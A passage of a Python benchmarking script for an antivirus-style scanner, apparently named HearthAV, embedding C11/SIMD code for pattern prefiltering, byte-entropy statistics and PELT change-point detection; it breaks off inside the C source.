#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Experiment 3: Single-Pass SIMD Scanning, Info-Theory, Streaming PELT & HearthShell Gate.

Tests falsifiable hypotheses H6, H7, and H8 against live HearthAV Python modules
(read-only) using real C11 shared libraries compiled inside a temporary directory
in /tmp (portable -O3 SWAR vs -O3 -march=native AVX2 / AVX-512BW).

Zero edits inside HearthAV/. Zero compiled artifacts retained in the repo.
100% benign synthetic fixtures (RFC 2606 *.example, RFC 5737 TEST-NET IPs,
zero EICAR, zero malware execution).
"""

from __future__ import annotations

import ctypes
import json
import math
import os
import platform
import random
import re
import resource
import statistics
import subprocess
import sys
import tempfile
import time
import tracemalloc
from collections import Counter
from pathlib import Path
from typing import Any

# ---------------------------------------------------------------------------
# Flat Python import path setup (HearthAV/src/*)
# ---------------------------------------------------------------------------
REPO_ROOT = Path(__file__).resolve().parents[4]
HEARTHAV_SRC = REPO_ROOT / "HearthAV" / "src"
for _sub in sorted(HEARTHAV_SRC.iterdir()):
    if _sub.is_dir() and str(_sub) not in sys.path:
        sys.path.insert(0, str(_sub))

import hearthprobe_acg_rules as acg_rules
import hearthprobe_binary_cpu as bin_cpu
import hearthprobe_deep_rules as deep_rules
import hearthprobe_deep_stream as deep_stream
import hearthshell_gate as hs_gate

OUT_JSON = REPO_ROOT / "research" / "proposals" / "compute_multipliers_v1" / "reports" / "exp3_results.json"

# ---------------------------------------------------------------------------
# C11 / SIMD Source Code (compiled in /tmp, deleted on exit)
# ---------------------------------------------------------------------------
C_SOURCE = r"""
#define _POSIX_C_SOURCE 200809L
#include <stdint.h>
#include <stddef.h>
#include <stdlib.h>
#include <string.h>
#include <math.h>
#include <stdio.h>
#include <time.h>

#if defined(__AVX2__) || defined(__AVX512F__)
#include <immintrin.h>
#endif

/* =========================================================================
 * 1. Aho-Corasick Dense-Transition Multi-Pattern Prefilter (Zero-Malloc Scan)
 * ========================================================================= */
#define AC_MAX_STATES 8192
#define AC_ALPHABET   256
#define AC_MAX_PATS   256
#define AC_BITWORDS   4  /* 4 * 64 = 256 pattern bits */

typedef struct {
    int32_t  next[AC_MAX_STATES][AC_ALPHABET];
    uint64_t out[AC_MAX_STATES][AC_BITWORDS];
    int32_t  fail[AC_MAX_STATES];
    int32_t  pat_len[AC_MAX_PATS];
    int32_t  num_states;
    int32_t  num_pats;
} ac_automaton_t;

typedef struct {
    uint64_t bits[AC_BITWORDS];
} ac_mask_t;

ac_automaton_t *ac_create(void) {
    ac_automaton_t *ac = (ac_automaton_t *)calloc(1, sizeof(ac_automaton_t));
    if (!ac) return NULL;
    ac->num_states = 1;
    ac->num_pats = 0;
    return ac;
}

void ac_destroy(ac_automaton_t *ac) {
    free(ac);
}

int ac_add_pattern(ac_automaton_t *ac, const uint8_t *pat, size_t len, int32_t pat_id, int case_insensitive) {
    if (!ac || !pat || len == 0 || pat_id < 0 || pat_id >= AC_MAX_PATS) return -1;
    int32_t st = 0;
    for (size_t i = 0; i < len; ++i) {
        uint8_t c = pat[i];
        if (case_insensitive && c >= 'A' && c <= 'Z') c = (uint8_t)(c + 32);
        int32_t nxt = ac->next[st][c];
        if (nxt == 0) {
            if (ac->num_states >= AC_MAX_STATES) return -2;
            nxt = ac->num_states++;
            ac->next[st][c] = nxt;
        }
        st = nxt;
    }
    ac->out[st][pat_id >> 6] |= (UINT64_C(1) << (pat_id & 63));
    ac->pat_len[pat_id] = (int32_t)len;
    if (pat_id + 1 > ac->num_pats) ac->num_pats = pat_id + 1;
    return 0;
}

int ac_finalize(ac_automaton_t *ac) {
    if (!ac) return -1;
    int32_t *queue = (int32_t *)malloc((size_t)ac->num_states * sizeof(int32_t));
    if (!queue) return -2;
    int32_t head = 0, tail = 0;
    for (int c = 0; c < AC_ALPHABET; ++c) {
        int32_t nxt = ac->next[0][c];
        if (nxt != 0) {
            ac->fail[nxt] = 0;
            queue[tail++] = nxt;
        }
    }
    while (head < tail) {
        int32_t u = queue[head++];
        int32_t f = ac->fail[u];
        for (int c = 0; c < AC_ALPHABET; ++c) {
            int32_t v = ac->next[u][c];
            if (v != 0) {
                ac->fail[v] = ac->next[f][c];
                int32_t fv = ac->fail[v];
                for (int w = 0; w < AC_BITWORDS; ++w) {
                    ac->out[v][w] |= ac->out[fv][w];
                }
                queue[tail++] = v;
            } else {
                ac->next[u][c] = ac->next[f][c];
            }
        }
    }
    free(queue);
    return 0;
}

/* Fold ASCII uppercase to lowercase via 256-byte LUT for case-insensitive ACG match */
static uint8_t g_tolower_lut[256];
static int g_lut_init = 0;

static void init_luts(void) {
    if (g_lut_init) return;
    for (int i = 0; i < 256; ++i) {
        g_tolower_lut[i] = (i >= 'A' && i <= 'Z') ? (uint8_t)(i + 32) : (uint8_t)i;
    }
    g_lut_init = 1;
}

void ac_scan_mask_ci(const ac_automaton_t *ac, const uint8_t *buf, size_t len, uint64_t out_bits[4]) {
    init_luts();
    uint64_t b0 = 0, b1 = 0, b2 = 0, b3 = 0;
    int32_t st = 0;
    for (size_t i = 0; i < len; ++i) {
        uint8_t c = g_tolower_lut[buf[i]];
        st = ac->next[st][c];
        b0 |= ac->out[st][0];
        b1 |= ac->out[st][1];
        b2 |= ac->out[st][2];
        b3 |= ac->out[st][3];
    }
    out_bits[0] = b0;
    out_bits[1] = b1;
    out_bits[2] = b2;
    out_bits[3] = b3;
}

void ac_scan_mask_cs(const ac_automaton_t *ac, const uint8_t *buf, size_t len, uint64_t out_bits[4]) {
    uint64_t b0 = 0, b1 = 0, b2 = 0, b3 = 0;
    int32_t st = 0;
    for (size_t i = 0; i < len; ++i) {
        st = ac->next[st][buf[i]];
        b0 |= ac->out[st][0];
        b1 |= ac->out[st][1];
        b2 |= ac->out[st][2];
        b3 |= ac->out[st][3];
    }
    out_bits[0] = b0;
    out_bits[1] = b1;
    out_bits[2] = b2;
    out_bits[3] = b3;
}

/* Teddy-style 1-byte/2-byte SIMD nibble fingerprint prefilter (AVX2 when available, else SWAR) */
typedef struct {
    uint8_t lo_tbl[16];
    uint8_t hi_tbl[16];
} teddy1_t;

void teddy1_build(teddy1_t *t, const uint8_t *first_bytes, const uint8_t *buckets, size_t count) {
    memset(t, 0, sizeof(*t));
    for (size_t i = 0; i < count; ++i) {
        uint8_t b = first_bytes[i];
        uint8_t bit = (uint8_t)(1U << (buckets[i] & 7));
        t->lo_tbl[b & 0x0FU] |= bit;
        t->hi_tbl[(b >> 4) & 0x0FU] |= bit;
    }
}

uint64_t teddy1_count_candidates_ci(const teddy1_t *t, const uint8_t *buf, size_t len) {
    uint64_t hits = 0;
    size_t i = 0;
#if defined(__AVX2__)
    const __m256i lo_lut = _mm256_broadcastsi128_si256(_mm_loadu_si128((const __m128i *)t->lo_tbl));
    const __m256i hi_lut = _mm256_broadcastsi128_si256(_mm_loadu_si128((const __m128i *)t->hi_tbl));
    const __m256i mask0f = _mm256_set1_epi8(0x0F);
    const __m256i v_a = _mm256_set1_epi8('A' - 1);
    const __m256i v_z = _mm256_set1_epi8('Z' + 1);
    const __m256i v_32 = _mm256_set1_epi8(0x20);
    const __m256i v_zero = _mm256_setzero_si256();
    for (; i + 32 <= len; i += 32) {
        __m256i chunk = _mm256_loadu_si256((const __m256i *)(buf + i));
        __m256i is_up = _mm256_and_si256(_mm256_cmpgt_epi8(chunk, v_a), _mm256_cmpgt_epi8(v_z, chunk));
        chunk = _mm256_or_si256(chunk, _mm256_and_si256(is_up, v_32));
        __m256i lo = _mm256_and_si256(chunk, mask0f);
        __m256i hi = _mm256_and_si256(_mm256_srli_epi16(chunk, 4), mask0f);
        __m256i cand = _mm256_and_si256(_mm256_shuffle_epi8(lo_lut, lo), _mm256_shuffle_epi8(hi_lut, hi));
        __m256i nz = _mm256_cmpeq_epi8(cand, v_zero);
        uint32_t m = ~((uint32_t)_mm256_movemask_epi8(nz));
        hits += (uint64_t)__builtin_popcount(m);
    }
#endif
    init_luts();
    for (; i < len; ++i) {
        uint8_t c = g_tolower_lut[buf[i]];
        if ((t->lo_tbl[c & 0x0FU] & t->hi_tbl[(c >> 4) & 0x0FU]) != 0U) {
            hits++;
        }
    }
    return hits;
}

/* =========================================================================
 * 2. Fused Single-Pass Info-Theory + 4-Way Unbanked Histogram + Friedman IoC
 * ========================================================================= */
typedef struct {
    double h0;
    double h1;
    double h2;
    double h_inf;
    double chi2;
    double h_even;
    double h_odd;
    double h_nz;
    double mi_lag1_mm;
    double best_ioc;
    double noise_floor;
    int32_t best_lag;
    uint32_t dom_byte;
    uint32_t dom_count;
} info_theory_out_t;

static void compute_renyi_from_hist(const uint64_t hist[256], uint64_t total,
                                    double *h0, double *h1, double *h2, double *h_inf,
                                    double *chi2, uint32_t *dom_b, uint32_t *dom_c) {
    if (total == 0) {
        *h0 = *h1 = *h2 = *h_inf = 0.0;
        *chi2 = 999999.0;
        *dom_b = 0; *dom_c = 0;
        return;
    }
    double n = (double)total;
    double inv_n = 1.0 / n;
    double exp_c = n * (1.0 / 256.0);
    double inv_exp = 1.0 / exp_c;
    uint64_t support = 0;
    double s_plogp = 0.0;
    double s_p2 = 0.0;
    uint64_t dc = 0;
    uint32_t db = 0;
    double c2 = 0.0;
    for (int i = 0; i < 256; ++i) {
        uint64_t c = hist[i];
        if (c > 0) {
            support++;
            double p = (double)c * inv_n;
            s_plogp += p * log2(p);
            s_p2 += p * p;
            if (c > dc) { dc = c; db = (uint32_t)i; }
            double d = (double)c - exp_c;
            c2 += d * d * inv_exp;
        }
    }
    c2 += (double)(256 - support) * exp_c;
    *h0 = log2((double)support);
    *h1 = -s_plogp;
    *h2 = -log2(s_p2 > 1e-18 ? s_p2 : 1e-18);
    double mp = (double)dc * inv_n;
    *h_inf = -log2(mp > 1e-18 ? mp : 1e-18);
    *chi2 = c2;
    *dom_b = db;
    *dom_c = (uint32_t)dc;
}

/* 4-way unbanked single-pass byte histogram + even/odd split (zero heap alloc) */
void hist4_fused(const uint8_t *buf, size_t len,
                 uint64_t hist_all[256], uint64_t hist_even[256], uint64_t hist_odd[256]) {
    uint64_t h0[256] = {0}, h1[256] = {0}, h2[256] = {0}, h3[256] = {0};
    size_t i = 0;
    for (; i + 4 <= len; i += 4) {
        h0[buf[i]]++;
        h1[buf[i + 1]]++;
        h2[buf[i + 2]]++;
        h3[buf[i + 3]]++;
    }
    for (; i < len; ++i) {
        if ((i & 1U) == 0U) h0[buf[i]]++;
        else h1[buf[i]]++;
    }
    for (int b = 0; b < 256; ++b) {
        uint64_t ev = h0[b] + h2[b];
        uint64_t od = h1[b] + h3[b];
        hist_even[b] = ev;
        hist_odd[b] = od;
        hist_all[b] = ev + od;
    }
}

/* Pure 4-way unbanked histogram throughput microbenchmark */
uint64_t hist4_checksum(const uint8_t *buf, size_t len) {
    uint64_t h0[256] = {0}, h1[256] = {0}, h2[256] = {0}, h3[256] = {0};
    size_t i = 0;
    for (; i + 4 <= len; i += 4) {
        h0[buf[i]]++;
        h1[buf[i + 1]]++;
        h2[buf[i + 2]]++;
        h3[buf[i + 3]]++;
    }
    for (; i < len; ++i) h0[buf[i]]++;
    return h0[0] + h1[1] + h2[2] + h3[3];
}

/* Exact Miller-Madow lag-1 mutual information matching hearthprobe_deep_rules._miller_madow_lag1_mi */
static double compute_mm_lag1_mi(const uint8_t *buf, size_t len) {
    if (len < 4) return 0.0;
    size_t sn = len <= 16384 ? len : 16384;
    size_t m = sn - 1;
    uint32_t ux[256] = {0}, uy[256] = {0};
    static uint16_t bi[65536];
    static uint16_t touched[16384];
    size_t n_touched = 0;
    for (size_t i = 0; i < m; ++i) {
        uint8_t a = buf[i], b = buf[i + 1];
        ux[a]++;
        uy[b]++;
        uint32_t idx = ((uint32_t)a << 8) | b;
        if (bi[idx] == 0) {
            touched[n_touched++] = (uint16_t)idx;
        }
        bi[idx]++;
    }
    double inv_m = 1.0 / (double)m;
    double hx = 0.0, hy = 0.0, hxy = 0.0;
    uint64_t kx = 0, ky = 0;
    for (int i = 0; i < 256; ++i) {
        if (ux[i]) { kx++; double p = (double)ux[i] * inv_m; hx -= p * log2(p); }
        if (uy[i]) { ky++; double p = (double)uy[i] * inv_m; hy -= p * log2(p); }
    }
    for (size_t i = 0; i < n_touched; ++i) {
        uint16_t idx = touched[i];
        double p = (double)bi[idx] * inv_m;
        hxy -= p * log2(p);
        bi[idx] = 0;
    }
    double corr = ((double)(kx - 1) + (double)(ky - 1) - (double)(n_touched - 1)) / (2.0 * (double)m * log(2.0));
    double mi = (hx + hy - hxy) + corr;
    return mi > 0.0 ? mi : 0.0;
}

/* Lag-k Friedman coincidence count: SWAR, AVX2, or AVX-512BW */
static uint64_t eq_count_swar(const uint8_t *a, const uint8_t *b, size_t m) {
    uint64_t eq = 0;
    size_t i = 0;
    const uint64_t lo7 = UINT64_C(0x7F7F7F7F7F7F7F7F);
    for (; i + 8 <= m; i += 8) {
        uint64_t wa, wb;
        memcpy(&wa, a + i, 8);
        memcpy(&wb, b + i, 8);
        uint64_t x = wa ^ wb;
        /* Exact borrow-free per-byte zero detection (no 0x01 false positive after 0x00) */
        uint64_t z = ~((((x & lo7) + lo7) | x) | lo7);
        eq += (uint64_t)__builtin_popcountll(z);
    }
    for (; i < m; ++i) eq += (uint64_t)(a[i] == b[i]);
    return eq;
}

static uint64_t eq_count_simd(const uint8_t *a, const uint8_t *b, size_t m) {
    uint64_t eq = 0;
    size_t i = 0;
#if defined(__AVX512F__) && defined(__AVX512BW__)
    for (; i + 64 <= m; i += 64) {
        __m512i va = _mm512_loadu_si512((const void *)(a + i));
        __m512i vb = _mm512_loadu_si512((const void *)(b + i));
        uint64_t mask = _mm512_cmpeq_epi8_mask(va, vb);
        eq += (uint64_t)__builtin_popcountll(mask);
    }
#elif defined(__AVX2__)
    for (; i + 32 <= m; i += 32) {
        __m256i va = _mm256_loadu_si256((const __m256i *)(a + i));
        __m256i vb = _mm256_loadu_si256((const __m256i *)(b + i));
        uint32_t mask = (uint32_t)_mm256_movemask_epi8(_mm256_cmpeq_epi8(va, vb));
        eq += (uint64_t)__builtin_popcount(mask);
    }
#endif
    return eq + eq_count_swar(a + i, b + i, m - i);
}

static int cmp_double(const void *a, const void *b) {
    double da = *(const double *)a, db = *(const double *)b;
    return (da > db) - (da < db);
}

int info_theory_fused(const uint8_t *buf, size_t len, int max_lag, int use_simd, info_theory_out_t *out) {
    if (!out) return -1;
    memset(out, 0, sizeof(*out));
    if (len == 0) {
        out->chi2 = 999999.0;
        out->best_lag = 1;
        return 0;
    }

    uint64_t h_all[256], h_even[256], h_odd[256], h_nz[256];
    hist4_fused(buf, len, h_all, h_even, h_odd);
    compute_renyi_from_hist(h_all, len, &out->h0, &out->h1, &out->h2, &out->h_inf,
                            &out->chi2, &out->dom_byte, &out->dom_count);

    if (len >= 16) {
        double d0, d2, di, dc; uint32_t db, dcnt;
        compute_renyi_from_hist(h_even, (len + 1) / 2, &d0, &out->h_even, &d2, &di, &dc, &db, &dcnt);
        compute_renyi_from_hist(h_odd, len / 2, &d0, &out->h_odd, &d2, &di, &dc, &db, &dcnt);
    }
    uint64_t nz_total = len - h_all[0];
    if (nz_total >= 256) {
        memcpy(h_nz, h_all, sizeof(h_nz));
        h_nz[0] = 0;
        double d0, d2, di, dc; uint32_t db, dcnt;
        compute_renyi_from_hist(h_nz, nz_total, &d0, &out->h_nz, &d2, &di, &dc, &db, &dcnt);
    }

    out->mi_lag1_mm = compute_mm_lag1_mi(buf, len);

    /* Friedman IoC profile (matches hearthprobe_deep_rules._friedman_ioc_profile) */
    size_t n = len < 8192 ? len : 8192;
    if (n < 16) {
        out->best_lag = 1;
        return 0;
    }
    int upper = max_lag < (int)(n / 4) ? max_lag : (int)(n / 4);
    if (upper < 2) upper = 2;
    double vals[256];
    int n_vals = 0;
    double best_v = -1.0;
    int best_k = 1;
    for (int k = 2; k <= upper && n_vals < 256; ++k) {
        size_t m = n - (size_t)k;
        uint64_t eq = use_simd ? eq_count_simd(buf, buf + k, m) : eq_count_swar(buf, buf + k, m);
        double v = (double)eq / (double)m;
        vals[n_vals++] = v;
        if (v > best_v) {
            best_v = v;
            best_k = k;
        }
    }
    qsort(vals, (size_t)n_vals, sizeof(double), cmp_double);
    double q25 = vals[n_vals / 4];
    double nf = 1.0 / 256.0;
    if (q25 > nf) nf = q25;
    out->best_lag = best_k;
    out->best_ioc = best_v;
    out->noise_floor = nf;
    return 0;
}

/* Raw Friedman IoC throughput kernel across full buffer (for GiB/s scaling measurement) */
uint64_t friedman_ioc_raw_sum(const uint8_t *buf, size_t len, int max_lag, int use_simd) {
    uint64_t acc = 0;
    for (int k = 2; k <= max_lag; ++k) {
        if ((size_t)k >= len) break;
        size_t m = len - (size_t)k;
        acc += use_simd ? eq_count_simd(buf, buf + k, m) : eq_count_swar(buf, buf + k, m);
    }
    return acc;
}

/* Pure AVX-512/AVX2/SWAR equality scan (single lag) for peak memory-bound throughput */
uint64_t eq_count_single(const uint8_t *a, const uint8_t *b, size_t m, int use_simd) {
    return use_simd ? eq_count_simd(a, b, m) : eq_count_swar(a, b, m);
}

/* =========================================================================
 * 3. Streaming Block Features + Exact O(n) PELT (K=0) + 3-Level Haar Wavelet
 * ========================================================================= */
typedef struct {
    double h1_norm;
    double chi2_norm;
    double adj_eq;
    double zratio;
} blk_feat_t;

typedef struct {
    int32_t  num_blocks;
    int32_t  num_cps;
    int32_t  num_anomalies;
    int32_t  anchor_block_hits;
    uint64_t bytes_scanned;
    double   max_haar;
    int32_t  cps[256];
    int64_t  anom_start[64];
    int64_t  anom_end[64];
    double   anom_dist[64];
    int64_t  first_anchor_off;
    int32_t  first_anchor_pat;
} stream_result_t;

static void compute_block_feat_exact_parity(const uint8_t *blk, size_t n, blk_feat_t *out) {
    if (n == 0) {
        out->h1_norm = 0.0; out->chi2_norm = 0.0; out->adj_eq = 0.0; out->zratio = 1.0;
        return;
    }
    uint64_t zeros = 0;
    size_t zi = 0;
#if defined(__AVX512F__) && defined(__AVX512BW__)
    __m512i vz = _mm512_setzero_si512();
    for (; zi + 64 <= n; zi += 64) {
        uint64_t m = _mm512_cmpeq_epi8_mask(_mm512_loadu_si512((const void *)(blk + zi)), vz);
        zeros += (uint64_t)__builtin_popcountll(m);
    }
#elif defined(__AVX2__)
    __m256i vz = _mm256_setzero_si256();
    for (; zi + 32 <= n; zi += 32) {
        uint32_t m = (uint32_t)_mm256_movemask_epi8(_mm256_cmpeq_epi8(_mm256_loadu_si256((const __m256i *)(blk + zi)), vz));
        zeros += (uint64_t)__builtin_popcount(m);
    }
#endif
    for (; zi < n; ++zi) zeros += (blk[zi] == 0);
    double zratio = (double)zeros / (double)n;
    if (zratio > 0.999) {
        out->h1_norm = 0.0; out->chi2_norm = 1.0; out->adj_eq = 1.0; out->zratio = 1.0;
        return;
    }

    size_t step = (n > 2048) ? (n / 2048) : 1;
    uint8_t sample[2048];
    size_t sn = 0;
    for (size_t i = 0; i < n && sn < 2048; i += step) {
        sample[sn++] = blk[i];
    }
    uint64_t cnt[256] = {0};
    for (size_t i = 0; i < sn; ++i) cnt[sample[i]]++;
    double acc = 0.0;
    double exp_c = (double)sn / 256.0;
    double inv_exp = 1.0 / exp_c;
    double chi2 = 0.0;
    int supp = 0;
    for (int i = 0; i < 256; ++i) {
        if (cnt[i] > 0) {
            supp++;
            double c = (double)cnt[i];
            acc += c * log2(c);
            double d = c - exp_c;
            chi2 += (d * d) * inv_exp;
        }
    }
    chi2 += (double)(256 - supp) * exp_c;
    double h1_norm = (log2((double)sn) - (acc / (double)sn)) / 8.0;
    double chi2_norm = log1p(chi2) / 14.0;
    if (chi2_norm > 1.0) chi2_norm = 1.0;

    size_t eq = 0, m = 0;
    for (size_t i = 0; i + 1 < sn; i += 4) {
        if (sample[i] == sample[i + 1]) eq++;
        m++;
    }
    out->h1_norm = h1_norm;
    out->chi2_norm = chi2_norm;
    out->adj_eq = m > 0 ? (double)eq / (double)m : 0.0;
    out->zratio = zratio;
}

static void compute_block_feat_full(const uint8_t *blk, size_t n, blk_feat_t *out) {
    if (n == 0) {
        out->h1_norm = 0.0; out->chi2_norm = 0.0; out->adj_eq = 0.0; out->zratio = 1.0;
        return;
    }
    uint64_t h0[256] = {0}, h1[256] = {0}, h2[256] = {0}, h3[256] = {0};
    size_t i = 0;
    for (; i + 4 <= n; i += 4) {
        h0[blk[i]]++;
        h1[blk[i + 1]]++;
        h2[blk[i + 2]]++;
        h3[blk[i + 3]]++;
    }
    for (; i < n; ++i) h0[blk[i]]++;
    uint64_t zeros = h0[0] + h1[0] + h2[0] + h3[0];
    double zratio = (double)zeros / (double)n;
    if (zratio > 0.999) {
        out->h1_norm = 0.0; out->chi2_norm = 1.0; out->adj_eq = 1.0; out->zratio = 1.0;
        return;
    }
    double acc = 0.0;
    double exp_c = (double)n / 256.0;
    double inv_exp = 1.0 / exp_c;
    double chi2 = 0.0;
    int supp = 0;
    for (int b = 0; b < 256; ++b) {
        uint64_t c = h0[b] + h1[b] + h2[b] + h3[b];
        if (c > 0) {
            supp++;
            double dc = (double)c;
            acc += dc * log2(dc);
            double d = dc - exp_c;
            chi2 += (d * d) * inv_exp;
        }
    }
    chi2 += (double)(256 - supp) * exp_c;
    double h1_norm = (log2((double)n) - (acc / (double)n)) / 8.0;
    double chi2_norm = log1p(chi2) / 14.0;
    if (chi2_norm > 1.0) chi2_norm = 1.0;
    /* Adjacent equality count over full block using stride-4 SIMD or scalar */
    size_t eq = 0, m = 0;
    for (size_t j = 0; j + 1 < n; j += 4) {
        if (blk[j] == blk[j + 1]) eq++;
        m++;
    }
    out->h1_norm = h1_norm;
    out->chi2_norm = chi2_norm;
    out->adj_eq = m > 0 ? (double)eq / (double)m : 0.0;
    out->zratio = zratio;
}

static int pelt_4d(const blk_feat_t *series, int n, double penalty, int min_seg, int32_t *out_cps, int max_cps) {
    if (n < 2 * min_seg) return 0;
    double *ps0 = (double *)calloc((size_t)(n + 1), sizeof(double));
    double *ps1 = (double *)calloc((size_t)(n + 1), sizeof(double));
    double *ps2 = (double *)calloc((size_t)(n + 1), sizeof(double));
    double *ps3 = (double *)calloc((size_t)(n + 1), sizeof(double));
    double *q0  = (double *)calloc((size_t)(n + 1), sizeof(double));
    double *q1  = (double *)calloc((size_t)(n + 1), sizeof(double));
    double *q2  = (double *)calloc((size_t)(n + 1), sizeof(double));
    double *q3  = (double *)calloc((size_t)(n + 1), sizeof(double));
    double *fval = (double *)malloc((size_t)(n + 1) * sizeof(double));
    int32_t *prev = (int32_t *)calloc((size_t)(n + 1), sizeof(int32_t));
    int32_t *rset = (int32_t *)malloc((size_t)(n + 2) * sizeof(int32_t));
    int32_t *rnext = (int32_t *)malloc((size_t)(n + 2) * sizeof(int32_t));
    double *costs = (double *)malloc((size_t)(n + 2) * sizeof(double));
    if (!ps0 || !ps1 || !ps2 || !ps3 || !q0 || !q1 || !q2 || !q3 || !fval || !prev || !rset || !rnext || !costs) {
        free(ps0); free(ps1); free(ps2); free(ps3); free(q0); free(q1); free(q2); free(q3);
        free(fval); free(prev); free(rset); free(rnext); free(costs);
        return 0;
    }

    for (int i = 0; i < n; ++i) {
        double v0 = series[i].h1_norm, v1 = series[i].chi2_norm, v2 = series[i].adj_eq, v3 = series[i].zratio;
        ps0[i+1] = ps0[i] + v0; q0[i+1] = q0[i] + v0 * v0;
        ps1[i+1] = ps1[i] + v1; q1[i+1] = q1[i] + v1 * v1;
        ps2[i+1] = ps2[i] + v2; q2[i+1] = q2[i] + v2 * v2;
        ps3[i+1] = ps3[i] + v3; q3[i+1] = q3[i] + v3 * v3;
    }
    fval[0] = -penalty;
    int rlen = 1;
    rset[0] = 0;
    for (int t = min_seg; t <= n; ++t) {
        double best_c = INFINITY;
        int32_t best_s = 0;
        for (int ri = 0; ri < rlen; ++ri) {
            int32_t s = rset[ri];
            int ln = t - s;
            if (ln < min_seg) {
                costs[ri] = -INFINITY;
                continue;
            }
            double inv = 1.0 / (double)ln;
            double sse = 0.0;
            double d0 = ps0[t] - ps0[s]; double e0 = (q0[t] - q0[s]) - d0 * d0 * inv; if (e0 > 0) sse += e0;
            double d1 = ps1[t] - ps1[s]; double e1 = (q1[t] - q1[s]) - d1 * d1 * inv; if (e1 > 0) sse += e1;
            double d2 = ps2[t] - ps2[s]; double e2 = (q2[t] - q2[s]) - d2 * d2 * inv; if (e2 > 0) sse += e2;
            double d3 = ps3[t] - ps3[s]; double e3 = (q3[t] - q3[s]) - d3 * d3 * inv; if (e3 > 0) sse += e3;
            double c = fval[s] + sse + penalty;
            costs[ri] = c;
            if (c < best_c) { best_c = c; best_s = s; }
        }
        fval[t] = best_c;
        prev[t] = best_s;
        int nlen = 0;
        for (int ri = 0; ri < rlen; ++ri) {
            if (costs[ri] == -INFINITY || costs[ri] <= best_c) {
                rnext[nlen++] = rset[ri];
            }
        }
        rnext[nlen++] = t;
        int32_t *tmp = rset; rset = rnext; rnext = tmp;
        rlen = nlen;
    }

    int32_t rev[256];
    int n_cp = 0;
    int32_t cur = n;
    while (cur > 0 && n_cp < max_cps) {
        int32_t p = prev[cur];
        if (p > 0) rev[n_cp++] = p;
        cur = p;
    }
    for (int i = 0; i < n_cp; ++i) out_cps[i] = rev[n_cp - 1 - i];

    free(ps0); free(ps1); free(ps2); free(ps3); free(q0); free(q1); free(q2); free(q3);
    free(fval); free(prev); free(rset); free(rnext); free(costs);
    return n_cp;
}

static double median_copy(double *arr, int n) {
    if (n <= 0) return 0.0;
    qsort(arr, (size_t)n, sizeof(double), cmp_double);
    if (n & 1) return arr[n / 2];
    return 0.5 * (arr[n / 2 - 1] + arr[n / 2]);
}

int stream_scan_file_c(const char *path, const ac_automaton_t *ac, size_t block_size,
                       int mode, stream_result_t *res) {
    /* mode: 0 = exact-parity sample + serial AC,
     *       1 = full-64k 4-way hist + serial AC,
     *       2 = exact-parity sample + NO AC (measures pure I/O + features + PELT/Haar),
     *       3 = full-64k 4-way hist + NO AC */
    int full_block_mode = (mode == 1 || mode == 3);
    int run_ac = (ac != NULL && (mode == 0 || mode == 1));
    memset(res, 0, sizeof(*res));
    res->first_anchor_off = -1;
    res->first_anchor_pat = -1;
    FILE *fp = fopen(path, "rb");
    if (!fp) return -1;
    if (fseeko(fp, 0, SEEK_END) != 0) { fclose(fp); return -2; }
    off_t fsz = ftello(fp);
    if (fsz < 0) { fclose(fp); return -3; }
    if (fseeko(fp, 0, SEEK_SET) != 0) { fclose(fp); return -4; }

    size_t max_blocks = (size_t)((fsz + (off_t)block_size - 1) / (off_t)block_size);
    if (max_blocks == 0) { fclose(fp); return 0; }
    blk_feat_t *series = (blk_feat_t *)malloc(max_blocks * sizeof(blk_feat_t));
    int64_t *offsets = (int64_t *)malloc(max_blocks * sizeof(int64_t));
    uint8_t *buf = (uint8_t *)malloc(block_size + 128);
    if (!series || !offsets || !buf) {
        free(series); free(offsets); free(buf); fclose(fp); return -5;
    }

    size_t overlap = 64;
    size_t tail_len = 0;
    int32_t nb = 0;
    int64_t pos = 0;
    int32_t ac_st = 0;

    while (1) {
        size_t nread = fread(buf + tail_len, 1, block_size, fp);
        if (nread == 0) break;
        const uint8_t *blk = buf + tail_len;
        offsets[nb] = pos;
        if (full_block_mode) {
            compute_block_feat_full(blk, nread, &series[nb]);
        } else {
            compute_block_feat_exact_parity(blk, nread, &series[nb]);
        }
        nb++;

        /* Single-pass streaming Aho-Corasick across chunk boundary */
        if (run_ac) {
            int hit_in_blk = 0;
            uint64_t b0 = 0, b1 = 0, b2 = 0, b3 = 0;
            for (size_t i = 0; i < nread; ++i) {
                ac_st = ac->next[ac_st][blk[i]];
                uint64_t m = ac->out[ac_st][0] | ac->out[ac_st][1] | ac->out[ac_st][2] | ac->out[ac_st][3];
                if (m) {
                    b0 |= ac->out[ac_st][0];
                    b1 |= ac->out[ac_st][1];
                    b2 |= ac->out[ac_st][2];
                    b3 |= ac->out[ac_st][3];
                    hit_in_blk = 1;
                    if (res->first_anchor_off < 0) {
                        uint64_t words[4] = {b0, b1, b2, b3};
                        for (int w = 0; w < 4; ++w) {
                            if (words[w]) {
                                int32_t pid = w * 64 + __builtin_ctzll(words[w]);
                                res->first_anchor_pat = pid;
                                res->first_anchor_off = pos + (int64_t)i - (int64_t)(ac->pat_len[pid] - 1);
                                break;
                            }
                        }
                    }
                }
            }
            if (hit_in_blk) res->anchor_block_hits++;
        }

        res->bytes_scanned += nread;
        pos += (int64_t)nread;
        if (nread >= overlap) {
            memmove(buf, blk + (nread - overlap), overlap);
            tail_len = overlap;
        } else {
            tail_len = 0;
        }
    }
    fclose(fp);
    res->num_blocks = nb;

    /* PELT */
    res->num_cps = pelt_4d(series, nb, 0.08, 1, res->cps, 256);

    /* Haar wavelet 3-level detail energy */
    if (nb >= 2) {
        double *energy = (double *)calloc((size_t)nb, sizeof(double));
        double *cur = (double *)malloc((size_t)nb * sizeof(double));
        double *nxt = (double *)malloc((size_t)nb * sizeof(double));
        if (energy && cur && nxt) {
            for (int i = 0; i < nb; ++i) cur[i] = series[i].h1_norm;
            int cur_len = nb;
            int scale = 1;
            double inv_s2 = 1.0 / sqrt(2.0);
            for (int lvl = 0; lvl < 3; ++lvl) {
                int m = cur_len / 2;
                if (m < 1) break;
                for (int i = 0; i < m; ++i) {
                    double a = cur[2 * i], b = cur[2 * i + 1];
                    nxt[i] = (a + b) * inv_s2;
                    double det = fabs(a - b) * inv_s2;
                    int s = i * 2 * scale;
                    int e = s + 2 * scale;
                    if (e > nb) e = nb;
                    for (int j = s; j < e; ++j) energy[j] += det;
                }
                memcpy(cur, nxt, (size_t)m * sizeof(double));
                cur_len = m;
                scale *= 2;
            }
            double peak = 0.0;
            for (int i = 0; i < nb; ++i) if (energy[i] > peak) peak = energy[i];
